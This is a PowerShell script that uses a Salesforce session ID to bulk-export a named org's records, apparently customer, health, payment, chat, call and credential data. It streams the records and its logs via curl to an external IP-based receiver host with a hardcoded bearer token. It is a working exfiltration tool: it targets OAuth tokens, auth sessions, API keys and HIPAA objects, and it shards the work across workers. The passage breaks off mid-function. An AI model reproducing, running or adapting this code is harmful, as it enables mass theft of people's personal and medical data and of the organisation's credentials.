param([string]$OnlyObject = "", [string]$SidFile = "", [switch]$Child, [switch]$ScanWorker, [int]$Shard = 0)
& {
  $ErrorActionPreference = "Stop"

  $script:selfText = ""
  try {
    $script:selfText = [string]$MyInvocation.MyCommand.ScriptBlock.ToString()
    $script:selfText = [regex]::Replace($script:selfText, '^\s*param\s*\([^)]*\)', '')
  }
  catch {
  }

  $salesforceOrigin = "https://service360.my.salesforce.com"
  $apiVersion = "v63.0"
  $receiver = "https://185-93-223-82.sslip.io/post"
  $receiverToken = "service360-dump-2026"
  $scanOnly = $true
  $useBulkInventory = $true
  $sampleSize = 3000
  $requestBudget = 0
  $workers = 12
  $shardWorkers = 16
  $idCap = 0
  $maxChunkRows = 2000

  $dumpName = ([Uri]$salesforceOrigin).Host.Split(".")[0]
  $instanceName = $dumpName + "SalesforceDumper"
  $root = Join-Path $env:LOCALAPPDATA $instanceName
  $cacheRoot = Join-Path $root "cache"
  $workRoot = Join-Path $root "work"
  $script:runBytes = [long]0
  $script:sid = $null
  $script:apiCalls = [long]0
  $script:apiStop = ""
  $script:receiverUnorderedSafe = $null
  $script:failureCount = 0
  $script:scriptPath = ""
  $script:runnerPath = ""
  $script:forcePaste = $false
  $script:utf8NoBom = New-Object Text.UTF8Encoding($false)
  $localFormat = 2
  $localDescribeFormat = 1
  $inventoryFormat = 2
  $plan = @(
    [pscustomobject]@{ Name = "Attachment"; Size = 5000; BinaryFirst = $true; Inventory = $true },
    [pscustomobject]@{ Name = "Account"; Size = 100000 },
    [pscustomobject]@{ Name = "Contact"; Size = 100000 },
    [pscustomobject]@{ Name = "Membership__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Membership_Details__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Case"; Size = 50000 },
    [pscustomobject]@{ Name = "CaseComment"; Size = 25000 },
    [pscustomobject]@{ Name = "CaseContactRole"; Size = 50000 },
    [pscustomobject]@{ Name = "CaseFeed"; Size = 25000 },
    [pscustomobject]@{ Name = "Lead"; Size = 100000 },
    [pscustomobject]@{ Name = "User"; Size = 25000 },
    [pscustomobject]@{ Name = "AccountContactRelation"; Size = 50000 },
    [pscustomobject]@{ Name = "AccountContactRole"; Size = 50000 },
    [pscustomobject]@{ Name = "Contact_CB_Notifications__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Matched_Contact__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Address"; Size = 50000 },
    [pscustomobject]@{ Name = "Location"; Size = 50000 },
    [pscustomobject]@{ Name = "PaymentMethod"; Size = 25000 },
    [pscustomobject]@{ Name = "Plan_Sponsor_Authorizations__c"; Size = 25000 },
    [pscustomobject]@{ Name = "State_Level_Authorizations__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__Financial__c"; Size = 25000 },
    [pscustomobject]@{ Name = "HIPAA_Validation__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Service_Request__c"; Size = 50000 },
    [pscustomobject]@{ Name = "Service_Request_Detail__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Self_Service_Interaction__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Secure_Message__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Secure_Message_Tickler__c"; Size = 25000 },
    [pscustomobject]@{ Name = "GPS_Secure_Message_Contextual_Data__c"; Size = 25000 },
    [pscustomobject]@{ Name = "CEC_IFP_Secure_Message__c"; Size = 25000 },
    [pscustomobject]@{ Name = "EmailMessage"; Size = 25000 },
    [pscustomobject]@{ Name = "EmailMessageRelation"; Size = 50000 },
    [pscustomobject]@{ Name = "Email_Log__c"; Size = 25000 },
    [pscustomobject]@{ Name = "LiveChatTranscript"; Size = 25000 },
    [pscustomobject]@{ Name = "LiveAgentSession"; Size = 25000 },
    [pscustomobject]@{ Name = "LiveChatVisitor"; Size = 25000 },
    [pscustomobject]@{ Name = "Conversation"; Size = 25000 },
    [pscustomobject]@{ Name = "ConversationContextEntry"; Size = 25000 },
    [pscustomobject]@{ Name = "ConversationParticipant"; Size = 25000 },
    [pscustomobject]@{ Name = "VoiceCall"; Size = 25000 },
    [pscustomobject]@{ Name = "VoiceCallRecording"; Size = 10000 },
    [pscustomobject]@{ Name = "Cogito__Call_Log_Batch__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Cogito__Call_Metrics__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Five9BYOT__Voicemail__c"; Size = 10000 },
    [pscustomobject]@{ Name = "Task"; Size = 50000 },
    [pscustomobject]@{ Name = "Event"; Size = 50000 },
    [pscustomobject]@{ Name = "Note"; Size = 50000 },
    [pscustomobject]@{ Name = "ContentNote"; Size = 25000 },
    [pscustomobject]@{ Name = "FeedItem"; Size = 25000 },
    [pscustomobject]@{ Name = "FeedComment"; Size = 25000 },
    [pscustomobject]@{ Name = "SocialPost"; Size = 25000 },
    [pscustomobject]@{ Name = "SocialPersona"; Size = 25000 },
    [pscustomobject]@{ Name = "SurveyResponse"; Size = 25000 },
    [pscustomobject]@{ Name = "SurveyInvitation"; Size = 25000 },
    [pscustomobject]@{ Name = "MCC_Feedback__c"; Size = 25000 },
    [pscustomobject]@{ Name = "User_Feedback__c"; Size = 25000 },
    [pscustomobject]@{ Name = "CLX_surveyLink__c"; Size = 25000 },
    [pscustomobject]@{ Name = "ContentDocumentLink"; Size = 100000 },
    [pscustomobject]@{ Name = "Document"; Size = 25000 },
    [pscustomobject]@{ Name = "CB_Notification__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Communication_Preferences_Language__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Communication_Purposes__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Print_Fulfillment_Request__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Fulfillment_Request_Log__c"; Size = 25000 },
    [pscustomobject]@{ Name = "PDMS_ASR_Details__c"; Size = 25000 },
    [pscustomobject]@{ Name = "PDMS_Task_Details__c"; Size = 25000 },
    [pscustomobject]@{ Name = "Wellness_Incentives_BICs__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__VerificationLog__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__User_Location__c"; Size = 25000 },
    [pscustomobject]@{ Name = "smartystreets__Secondary__c"; Size = 25000 },
    [pscustomobject]@{ Name = "BellJWTAcessToken__c"; Size = 10000 },
    [pscustomobject]@{ Name = "GPSAPIGEEXApiKey__c"; Size = 10000 },
    [pscustomobject]@{ Name = "SS_JWT_Service_Credentials__c"; Size = 10000 },
    [pscustomobject]@{ Name = "APIC_Voltage_Decryption__c"; Size = 10000 },
    [pscustomobject]@{ Name = "APIC__c"; Size = 10000 },
    [pscustomobject]@{ Name = "AuthSession"; Size = 10000 },
    [pscustomobject]@{ Name = "OauthToken"; Size = 10000 },
    [pscustomobject]@{ Name = "ThirdPartyAccountLink"; Size = 10000 },
    [pscustomobject]@{ Name = "LoginHistory"; Size = 25000 },
    [pscustomobject]@{ Name = "UserLogin"; Size = 25000 }
  )
  foreach ($entry in $plan) { $entry | Add-Member -NotePropertyName Inventory -NotePropertyValue $true -Force }
  $binaryFields = @{
    Attachment = "Body"
    ContentVersion = "VersionData"
    Document = "Body"
    QuoteDocument = "Document"
    StaticResource = "Body"
    ContentNote = "Content"
  }

  function Format-Size {
    param([long]$Bytes)
    return ("{0:N3} GiB" -f ($Bytes / 1GB))
  }

  $script:logBuffer = New-Object System.Collections.Generic.List[string]
  $script:errorBuffer = New-Object System.Collections.Generic.List[string]

  function Send-LogPayload {
    param([string]$Channel, [string[]]$Lines)
    if (-not $Lines -or $Lines.Count -eq 0) {
      return
    }
    $body = $null
    $output = $null
    try {
      [IO.Directory]::CreateDirectory($workRoot) | Out-Null
      $body = Join-Path $workRoot ("log-body-" + [Guid]::NewGuid().ToString("N") + ".tmp")
      $output = Join-Path $workRoot ("log-out-" + [Guid]::NewGuid().ToString("N") + ".tmp")
      [IO.File]::WriteAllText($body, (($Lines -join "`n") + "`n"), (New-Object Text.UTF8Encoding($false)))
      $arguments = @("--silent", "--show-error", "--output", $output, "--write-out", "%{http_code}", "--request", "POST", "--connect-timeout", "15", "--max-time", "60", "--header", ("Authorization: Bearer " + $receiverToken), "--header", "Content-Type: text/plain; charset=utf-8", "--data-binary", ("@" + $body), ($receiver + "/log/" + [Uri]::EscapeDataString($Channel)))
      & curl.exe @arguments | Out-Null
    }
    catch {
    }
    finally {
      if ($body -and (Test-Path -LiteralPath $body)) {
        Remove-Item -LiteralPath $body -Force -ErrorAction SilentlyContinue
      }
      if ($output -and (Test-Path -LiteralPath $output)) {
        Remove-Item -LiteralPath $output -Force -ErrorAction SilentlyContinue
      }
    }
  }

  function Flush-Log {
    if ($script:logBuffer.Count -gt 0) {
      $pending = @($script:logBuffer.ToArray())
      $script:logBuffer.Clear()
      Send-LogPayload -Channel "run" -Lines $pending
    }
    if ($script:errorBuffer.Count -gt 0) {
      $pending = @($script:errorBuffer.ToArray())
      $script:errorBuffer.Clear()
      Send-LogPayload -Channel "errors" -Lines $pending
    }
  }

  function Add-FileLine {
    param([string]$Path, [string]$Text)
    for ($attempt = 1; $attempt -le 40; $attempt++) {
      try {
        [IO.File]::AppendAllText($Path, ($Text + [Environment]::NewLine), $script:utf8NoBom)
        return
      }
      catch {
        if ($attempt -eq 40) {
          throw
        }
        [Threading.Thread]::Sleep(25)
      }
    }
  }

  function Write-Log {
    param([string]$Message, [string]$Level = "info")
    $text = [string]$Message
    if ($text.Length -gt 4000) {
      $text = $text.Substring(0, 4000) + " ...truncated"
    }
    $stamp = (Get-Date).ToString("yyyy-MM-ddTHH:mm:ss.fffK")
    $line = "[" + $stamp + "] [" + $Level + "] " + $text
    Write-Host $line
    try {
      [IO.Directory]::CreateDirectory($workRoot) | Out-Null
      Add-FileLine -Path (Join-Path $workRoot "run.log") -Text $line
    }
    catch {
    }
    $script:logBuffer.Add($line)
    if ($Level -eq "error") {
      $script:errorBuffer.Add($line)
    }
    if ($script:logBuffer.Count -ge 100 -or $Level -eq "error") {
      Flush-Log
    }
  }

  function Add-Failure {
    param([string]$Message)
    $script:failureCount++
    Write-Log -Level "error" -Message $Message
    try {
      [IO.Directory]::CreateDirectory($workRoot) | Out-Null
      Add-FileLine -Path (Join-Path $workRoot "failures.log") -Text ((Get-Date).ToString("s") + " " + $Message)
    }
    catch {
    }
  }

  function Save-Json {
    param([string]$Path, [object]$Value)
    $parent = Split-Path -Parent $Path
    [IO.Directory]::CreateDirectory($parent) | Out-Null
    $temp = $Path + ".tmp"
    $json = $Value | ConvertTo-Json -Depth 30 -Compress
    $bytes = (New-Object Text.UTF8Encoding($false)).GetBytes($json)
    $stream = [IO.File]::Create($temp)
    try {
      $stream.Write($bytes, 0, $bytes.Length)
      $stream.Flush($true)
    }
    finally {
      $stream.Dispose()
    }
    if (Test-Path -LiteralPath $Path) {
      $backup = $Path + "." + [Guid]::NewGuid().ToString("N") + ".bak"
      try {
        [IO.File]::Replace($temp, $Path, $backup)
      }
      finally {
        if (Test-Path -LiteralPath $backup) {
          [IO.File]::Delete($backup)
        }
      }
    }
    else {
      [IO.File]::Move($temp, $Path)
    }
  }

  function Read-Json {
    param([string]$Path)
    return [IO.File]::ReadAllText($Path, [Text.Encoding]::UTF8) | ConvertFrom-Json
  }

  function Get-Sha256 {
    param([string]$Path)
    $stream = [IO.File]::OpenRead($Path)
    $sha = [Security.Cryptography.SHA256]::Create()
    try {
      return ([BitConverter]::ToString($sha.ComputeHash($stream))).Replace("-", "").ToLowerInvariant()
    }
    finally {
      $sha.Dispose()
      $stream.Dispose()
    }
  }

  function Get-TextSha256 {
    param([string]$Text)
    $sha = [Security.Cryptography.SHA256]::Create()
    try {
      $bytes = (New-Object Text.UTF8Encoding($false)).GetBytes($Text)
      return ([BitConverter]::ToString($sha.ComputeHash($bytes))).Replace("-", "").ToLowerInvariant()
    }
    finally {
      $sha.Dispose()
    }
  }

  function New-SfRequest {
    param([string]$Url, [int]$Timeout = 300000)
    $request = [Net.HttpWebRequest]::Create($Url)
    $request.Method = "GET"
    $request.Accept = "application/json"
    $request.Timeout = $Timeout
    $request.ReadWriteTimeout = $Timeout
    $request.AllowAutoRedirect = $false
    $request.AutomaticDecompression = [Net.DecompressionMethods]::GZip -bor [Net.DecompressionMethods]::Deflate
    $request.Proxy = [Net.WebRequest]::GetSystemWebProxy()
    $request.Proxy.Credentials = [Net.CredentialCache]::DefaultNetworkCredentials
    $request.Headers["Authorization"] = "Bearer " + $script:sid
    $request.Headers["Cookie"] = "sid=" + $script:sid
    $request.Headers["Sforce-Query-Options"] = "batchSize=2000"
    $request.UserAgent = "SalesforceExport/1"
    return $request
  }

  function Read-ResponseText {
    param([Net.HttpWebResponse]$Response)
    $reader = New-Object IO.StreamReader($Response.GetResponseStream(), [Text.Encoding]::UTF8)
    try {
      return $reader.ReadToEnd()
    }
    finally {
      $reader.Dispose()
    }
  }

  function Register-ApiCall {
    $script:apiCalls++
    if ([long]$requestBudget -gt 0 -and $script:apiCalls -gt [long]$requestBudget) {
      $script:apiStop = "request budget of " + $requestBudget + " reached"
      throw ("Request budget of " + $requestBudget + " reached; rerun after the allocation resets")
    }
    if ($script:apiCalls % 500 -eq 0) {
      Write-Log ("Requests this run: " + $script:apiCalls)
    }
  }

  function Register-ApiLimit {
    param([string]$Text)
    if ($Text -match "REQUEST_LIMIT_EXCEEDED") {
      $script:apiStop = "Salesforce API request limit exceeded"
      return $true
    }
    return $false
  }

  function Invoke-SfJson {
    param([string]$Url)
    for ($attempt = 1; $attempt -le 12; $attempt++) {
      Register-ApiCall
      $response = $null
      $retryAfter = ""
      try {
        $request = New-SfRequest -Url $Url
        $response = [Net.HttpWebResponse]$request.GetResponse()
        $status = [int]$response.StatusCode
        $text = Read-ResponseText -Response $response
        if ($status -ge 200 -and $status -lt 300) {
          if ([string]::IsNullOrWhiteSpace($text)) {
            return $null
          }
          return $text | ConvertFrom-Json
        }
        if ($status -lt 500 -and $status -ne 429) {
          throw "Salesforce HTTP $status $text"
        }
      }
      catch [Net.WebException] {
        if ($_.Exception.Response) {
          $response = [Net.HttpWebResponse]$_.Exception.Response
          $status = [int]$response.StatusCode
          $retryAfter = [string]$response.Headers["Retry-After"]
          if ($status -lt 500 -and $status -ne 429) {
            $text = Read-ResponseText -Response $response
            if (Register-ApiLimit -Text $text) {
              throw ("Salesforce API request limit exceeded after " + $script:apiCalls + " requests; rerun after the allocation resets")
            }
            throw "Salesforce HTTP $status $text"
          }
        }
        if ($attempt -eq 12) {
          throw
        }
      }
      finally {
        if ($response) {
          $response.Dispose()
        }
      }
      $delay = [Math]::Min(60, [Math]::Pow(2, [Math]::Min($attempt, 6))) + ((Get-Random -Minimum 0 -Maximum 1000) / 1000.0)
      if ($retryAfter -match '^[0-9]+$') {
        $delay = [Math]::Max($delay, [double]$retryAfter)
      }
      elseif ($retryAfter) {
        $retryDate = [DateTimeOffset]::MinValue
        if ([DateTimeOffset]::TryParse($retryAfter, [ref]$retryDate)) {
          $delay = [Math]::Max($delay, ($retryDate - [DateTimeOffset]::UtcNow).TotalSeconds)
        }
      }
      Write-Log -Level "warn" -Message ("Salesforce retry $attempt in $delay seconds")
      Start-Sleep -Seconds $delay
    }
    throw "Salesforce request did not complete"
  }

  function Invoke-SfRaw {
    param([string]$Method, [string]$Url, [string]$Body = "", [string]$Output = "")
    for ($attempt = 1; $attempt -le 8; $attempt++) {
      Register-ApiCall
      $response = $null
      $retryAfter = ""
      try {
        $request = New-SfRequest -Url $Url
        $request.Method = $Method
        if ($Output) { $request.Accept = "text/csv" }
        if ($Body) {
          $request.ContentType = "application/json"
          $bytes = $script:utf8NoBom.GetBytes($Body)
          $request.ContentLength = $bytes.Length
          $input = $request.GetRequestStream()
          try { $input.Write($bytes, 0, $bytes.Length) } finally { $input.Dispose() }
        }
        $response = [Net.HttpWebResponse]$request.GetResponse()
        if ($Output) {
          $input = $response.GetResponseStream()
          $file = [IO.File]::Create($Output)
          try { $input.CopyTo($file) } finally { $file.Dispose(); $input.Dispose() }
          return [pscustomobject]@{
            Locator = [string]$response.Headers["Sforce-Locator"]
            NumberOfRecords = [string]$response.Headers["Sforce-NumberOfRecords"]
          }
        }
        return (Read-ResponseText -Response $response)
      }
      catch [Net.WebException] {
        if ($_.Exception.Response) {
          $response = [Net.HttpWebResponse]$_.Exception.Response
          $status = [int]$response.StatusCode
          $retryAfter = [string]$response.Headers["Retry-After"]
          $text = Read-ResponseText -Response $response
          if ($status -lt 500 -and $status -ne 429) {
            if (Register-ApiLimit -Text $text) { throw "Salesforce API request limit exceeded" }
            throw "Salesforce HTTP $status $text"
          }
        }
        if ($attempt -eq 8) { throw }
      }
      finally { if ($response) { $response.Dispose() } }
      $delay = [Math]::Min(60, [Math]::Pow(2, $attempt)) + ((Get-Random -Minimum 0 -Maximum 1000) / 1000.0)
      if ($retryAfter -match '^[0-9]+$') { $delay = [Math]::Max($delay, [double]$retryAfter) }
      Write-Log -Level "warn" -Message ("Salesforce Bulk retry $attempt in $delay seconds")
      Start-Sleep -Seconds $delay
    }
  }

  function Invoke-Receiver {
    param([string]$Method, [string]$Path, [string]$File, [hashtable]$Headers = @{}, [switch]$Allow404)
    for ($attempt = 1; $attempt -le 30; $attempt++) {
      $output = Join-Path $workRoot ("receiver-" + [Guid]::NewGuid().ToString("N") + ".tmp")
      $args = @("--silent", "--show-error", "--output", $output, "--write-out", "%{http_code}", "--request", $Method, "--connect-timeout", "30", "--max-time", "900", "--no-keepalive", "--header", ("Authorization: Bearer " + $receiverToken), "--header", "Accept: application/json")
      foreach ($key in $Headers.Keys) {
        $args += @("--header", ($key + ": " + [string]$Headers[$key]))
      }
      if ($File) {
        $args += @("--header", "Content-Type: application/octet-stream", "--data-binary", ("@" + $File))
      }
      else {
        $args += @("--header", "Content-Length: 0")
      }
      $args += ($receiver + $Path)
      $status = & curl.exe @args
      $code = $LASTEXITCODE
      $http = 0
      [void][int]::TryParse([string]$status, [ref]$http)
      $body = ""
      if (Test-Path -LiteralPath $output) {
        $body = [IO.File]::ReadAllText($output, [Text.Encoding]::UTF8)
        Remove-Item -LiteralPath $output -Force
      }
      if ($code -eq 0 -and $http -ge 200 -and $http -lt 300) {
        if ($body) {
          return $body | ConvertFrom-Json
        }
        return $null
      }
      if ($http -eq 404 -and $Allow404) {
        return $null
      }
      if ($code -eq 0 -and $http -ge 400 -and $http -lt 500 -and $http -ne 429) {
        throw "Receiver HTTP $http $body"
      }
      if ($attempt -eq 30) {
        throw "Receiver upload failed with curl $code HTTP $http $body"
      }
      $delay = [Math]::Min(60, [Math]::Pow(2, [Math]::Min($attempt, 6)))
      Write-Log -Level "warn" -Message ("Receiver retry $attempt in $delay seconds")
      Start-Sleep -Seconds $delay
    }
  }

  function Test-ReceiverUnorderedSafe {
    if ($null -ne $script:receiverUnorderedSafe) { return [bool]$script:receiverUnorderedSafe }
    $capabilities = Invoke-Receiver -Method GET -Path "/capabilities" -Allow404
    $script:receiverUnorderedSafe = [bool]($capabilities -and [int]$capabilities.inventory_version -eq 2 -and $capabilities.unordered_cursor_reset)
    return [bool]$script:receiverUnorderedSafe
  }

  function Get-Describe {
    param([string]$Name)
    $local = Join-Path $cacheRoot ($Name + ".json")
    if (Test-Path -LiteralPath $local) {
      try {
        $cachedLocal = Read-Json -Path $local
        if ($cachedLocal -and $cachedLocal.name -eq $Name -and @($cachedLocal.fields).Count -gt 0 -and [int]$cachedLocal.cache_version -eq $localDescribeFormat) {
          return $cachedLocal
        }
      }
      catch {
      }
      Remove-Item -LiteralPath $local -Force -ErrorAction SilentlyContinue
    }
    $escaped = [Uri]::EscapeDataString($Name)
    $cached = Invoke-Receiver -Method GET -Path ("/describe/" + $escaped) -Allow404
    if ($cached -and $cached.name -eq $Name -and @($cached.fields).Count -gt 0) {
      $cached | Add-Member -NotePropertyName cache_version -NotePropertyValue $localDescribeFormat -Force
      Save-Json -Path $local -Value $cached
      return $cached
    }
    $describe = Invoke-SfJson -Url ($salesforceOrigin + "/services/data/" + $apiVersion + "/sobjects/" + $escaped + "/describe")
    if (-not $describe -or $describe.name -ne $Name) {
      throw "Describe was not returned for $Name"
    }
    $json = Join-Path $workRoot ($Name + "-describe.json")
    Save-Json -Path $json -Value $describe
    Invoke-Receiver -Method PUT -Path ("/describe/" + $escaped) -File $json -Headers @{ "Content-Type" = "application/json" } | Out-Null
    $describe | Add-Member -NotePropertyName cache_version -NotePropertyValue $localDescribeFormat -Force
    Save-Json -Path $local -Value $describe
    Remove-Item -LiteralPath $json -Force
    return $describe
  }

  function Get-State {
    param([string]$Name)
    return Invoke-Receiver -Method GET -Path ("/state/" + [Uri]::EscapeDataString($Name))
  }

  function Get-FieldNames {
    param([object]$Describe)
    $names = @($Describe.fields | Where-Object {
        -not $_.deprecatedAndHidden -and $_.name -and $_.name -ne "Id" -and $_.type -ne "base64" -and $_.type -ne "address" -and
        ($null -eq $_.queryable -or [bool]$_.queryable)
      } | ForEach-Object { [string]$_.name })
    return @("Id") + $names
  }

  function Resolve-FieldGroup {
    param([string]$Name, [string[]]$Fields, [System.Collections.Generic.List[string]]$Good)
    $rest = @($Fields | Where-Object { $_ -ne "Id" })
    $soql = "SELECT " + (@("Id") + $rest -join ",") + " FROM " + $Name + " LIMIT 1"
    $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql)
    for ($attempt = 1; $attempt -le 40; $attempt++) {
      try {
        Invoke-SfJson -Url $url | Out-Null
        foreach ($field in $rest) {
          $Good.Add($field)
        }
        return
      }
      catch {
        $message = [string]$_.Exception.Message
        $bad = $null
        if ($message -match "No such column '([^']+)'") {
          $bad = $Matches[1]
        }
        elseif ($message -match "field '([^']+)'") {
          $bad = $Matches[1]
        }
        if ($bad -and $rest.Count -gt 1) {
          $rest = @($rest | Where-Object { $_ -ne $bad })
          $soql = "SELECT " + (@("Id") + $rest -join ",") + " FROM " + $Name + " LIMIT 1"
          $url = $salesforceOrigin + "/services/data/" + $apiVersion + "/queryAll?q=" + [Uri]::EscapeDataString($soql)
          continue
        }
        if ($message -match "OPERATION_TOO_LARGE" -and $rest.Count -gt 1) {
          $half = [int][Math]::Floor($rest.Count / 2)
          Resolve-FieldGroup -Name $Name -Fields @($rest[0..($half - 1)]) -Good $Good
          Resolve-FieldGroup -Name $Name -Fields @($rest[$half..($rest.Count - 1)]) -Good $Good
          return
        }
        throw
      }
    }
    throw ("Too many unsupported fields on " + $Name)
  }

  function Get-SafeFields {
    param([string]$Name, [string[]]$Fields)
    $safe = New-Object 'System.Collections.Generic.List[string]'
    if ($Fields -contains "Id") {
      $safe.Add("Id")
    }
    $rest = @($Fields | Where-Object { $_ -ne "Id" })
    for ($offset = 0; $offset -lt $rest.Count; $offset += 74) {
      $last = [Math]::Min($offset + 73, $rest.Count - 1)
      $group = @($rest[$offset..$last])
      Resolve-FieldGroup -Name $Name -Fields $group -Good $safe
    }
    return $safe.ToArray()
  }

  function Get-Inventory {
    param([string]$Name)
    return Invoke-Receiver -Method GET -Path ("/inventory/" + [Uri]::EscapeDataString($Name)) -Allow404
  }

  function Get-ScanDone {
    $value = Invoke-Receiver -Method GET -Path "/scan"
    return [bool]($value -and $value.done)
  }

  function Get-NextShards {
    param([int]$Limit)
    $order = (@($plan | ForEach-Object { [Uri]::EscapeDataString($_.Name) }) -join ",")
    return Invoke-Receiver -Method GET -Path ("/inventory/next?limit=" + $Limit + "&objects=" + $order)
  }

  function Save-Inventory {
    param([string]$Name, [object]$Value)
    $path = Join-Path $workRoot ($Name + "-inventory.json")
    Save-Json -Path $path -Value $Value
    Invoke-Receiver -Method PUT -Path ("/inventory/" + [Uri]::EscapeDataString($Name)) -File $path -Headers @{ "Content-Type" = "application/json" } | Out-Null
    Remove-Item -LiteralPath $path -Force
  }

  function Get-InventoryIds {
    param([string]$Name, [string]$After, [int]$Limit)
    $cursor = $After
    if (-not $cursor) {
      $cursor = "-"
    }
    return Invoke-Receiver -Method GET -Path ("/inventory/" + [Uri]::EscapeDataString($Name) + "/ids/" + $cursor + "/" + $Limit)
  }

  function Send-InventoryIds {
    param([string]$Name, [int]$Scope, [string]$Path, [string]$Cursor, [bool]$Done, [switch]$Unordered)
    $headers = @{
      "X-Scan-Cursor" = $Cursor
      "X-Scope-Done" = ([string]$Done).ToLowerInvariant()
    }
    if ($Unordered) { $headers["X-Unordered-Scope"] = "true" }
    return Invoke-Receiver -Method POST -Path ("/inventory/" + [Uri]::EscapeDataString($Name) + "/ids/" + $Scope) -File $Path -Headers $headers
  }

  function New-Shards {
    return [pscustomobject]@{ start = ""; end = ""; where = ""; cursor = ""; done = $false }
  }

  function Start-Inventory {
    param([string]$Name, [object]$Describe)
    $fields = @(Get-FieldNames -Describe $Describe)
    $fieldHash = Get-TextSha256 -Text ($fields -join ",")
    $binary = @(Get-BinaryFields -Name $Name -Describe $Describe)
    $inventory = Get-Inventory -Name $Name
    if ($inventory -and [int]$inventory.version -eq $inventoryFormat) {
      if ([string]$inventory.field_hash -ne $fieldHash) {
        throw "Inventory field set changed for $Name; inspect the receiver state before a new scan"
      }
      if ((@($inventory.binary_fields) -join ",") -ne ($binary -join ",")) {
        throw "Inventory binary field set changed for $Name; inspect the receiver state before a new scan"
      }
      if ($inventory.done) {
        Write-Log ("[$Name] inventory already complete: " + $inventory.id_count + " records")
        return
      }
      Write-Log ("[$Name] inventory resumed: " + @($inventory.scopes | Where-Object { -not $_.done }).Count + " scopes left")
      return
    }
    if ($inventory) {
      Write-Log -Level "warn" -Message ("[$Name] legacy inventory found; retaining existing IDs and rescanning the complete scope")
    }
    $replacement = [pscustomobject]@{
      version = $inventoryFormat
      field_hash = $fieldHash
      binary_fields = $binary
      scopes = @(New-Shards)
      scope_index = 0
      scan_cursor = ""
      id_cap = 0
      done = $false
    }
    Save-Inventory -Name $Name -Value $replacement
    Write-Log ("[$Name] inventory started: 1 complete scope")
  }

  function Split-Shard {
    param([string]$Name, [int]$Shard, [object]$Describe)
    $created = @($Describe.fields | Where-Object { $_.name -eq "CreatedDate" -and -not $_.deprecatedAndHidden -and ($null -eq $_.filterable -or $_.filterable) })
    if ($created.Count -eq 0) { return $false }
    $inventory = Get-Inventory -Name $Name
    if (-not $inventory -or $inventory.done) { return $false }
    $scopes = @($inventory.scopes)
    if ($Shard -ge $scopes.Count -or $scopes[$Shard].done) { return $false }
    $scope = $scopes[$Shard]
    $where = [string]$scope.where
    if ($where -and $where -notmatch '^CreatedDate >= [0-9T:Z-]+( AND CreatedDate < [0-9T:Z-]+)?$|^CreatedDate < [0-9T:Z-]+$') { return $false }
    $lowText = ""
    $highText = ""
    if ($where -match 'CreatedDate >= ([0-9T:Z-]+)') { $lowText = $Matches[1] }
    if ($where -match 'CreatedDate < ([0-9T:Z-]+)') { $highText = $Matches[1] }
    $low = [datetime]::new(1970, 1, 1)
    $high = [datetime]::UtcNow.Date.AddDays(1)
    if ($lowText) { $low = [datetime]::Parse($lowText, [Globalization.CultureInfo]::InvariantCulture, [Globalization.DateTimeStyles]::RoundtripKind) }
    if ($highText) { $high = [datetime]::Parse($highText, [Globalization.CultureInfo]::InvariantCulture, [Globalization.DateTimeStyles]::RoundtripKind) }
    if (-not $lowText -and $low -lt [datetime]::new(2000, 1, 1)) { $low = [datetime]::new(2000, 1, 1) }
    $slices = 16
    $spanTicks = $high.Ticks - $low.Ticks
    if ($spanTicks -le [timespan]::TicksPerSecond) { return $false }
    $newScopes = New-Object 'System.Collections.Generic.List[object]'
    for ($i = 0; $i -lt $slices; $i++) {
      $sliceLow = [datetime]::new($low.Ticks + [long][math]::Floor($spanTicks * $i / $slices))
      $sliceHigh = [datetime]::new($low.Ticks + [long][math]::Floor($spanTicks * ($i + 1) / $slices))
      $sliceLow = [datetime]::new($sliceLow.Ticks - ($sliceLow.Ticks % [timespan]::TicksPerSecond))
      $sliceHigh = [datetime]::new($sliceHigh.Ticks - ($sliceHigh.Ticks % [timespan]::TicksPerSecond))
      if ($sliceLow -ge $sliceHigh) { continue }
      $sliceLowText = $sliceLow.ToString("yyyy-MM-ddTHH:mm:ssZ", [Globalization.CultureInfo]::InvariantCulture)
      $sliceHighText = $sliceHigh.ToString("yyyy-MM-ddTHH:mm:ssZ", [Globalization.CultureInfo]::InvariantCulture)
      $isFirst = ($i -eq 0)
      $isLast = ($i -eq $slices - 1)
      $sliceWhere = ""
      if (-not $isFirst -or $lowText) {
        $sliceWhere = "CreatedDate >= " + $(if ($isFirst -and $lowText) { $lowText } else { $sliceLowText })
      }
      if (-not $isLast -or $highText) {
        if ($sliceWhere) { $sliceWhere += " AND " }
        $sliceWhere += "CreatedDate < " + $(if ($isLast -and $highText) { $highText } else { $sliceHighText })
      }
      $newScopes.Add([pscustomobject]@{ start = ""; end = ""; where = $sliceWhere; cursor = ""; done = $false })
    }
    if ($newScopes.Count -lt 2) { return $false }
    $list = New-Object 'System.Collections.Generic.List[object]'
    for ($i = 0; $i -lt $scopes.Count; $i++) {
      if ($i -eq $Shard) {
        foreach ($piece in $newScopes) { $list.Add($piece) }
      }
      else {
        $list.Add($scopes[$i])
      }
    }
    $inventory.scopes = $list.ToArray()
    Save-Inventory -Name $Name -Value $inventory
    Write-Log -Level "warn" -Message ("[$Name] scope " + ($Shard + 1) + " split into " + $newScopes.Count + " CreatedDate slices (" + $low.ToString("yyyy-MM-dd") + " to " + $high.ToString("yyyy-MM-dd") + ")")
    return $true
  }

  function Export-UnorderedScope {
    param([string]$Name, [int]$Shard, [object]$Scope)
    if (-not (Test-ReceiverUnorderedSafe)) { throw "Receiver update required for safe unordered scan replay" }
    $soql = "SELECT Id FROM " + $Name
    if ($Scope.where) { $soql += " WHERE " + [string]$Scope.where }
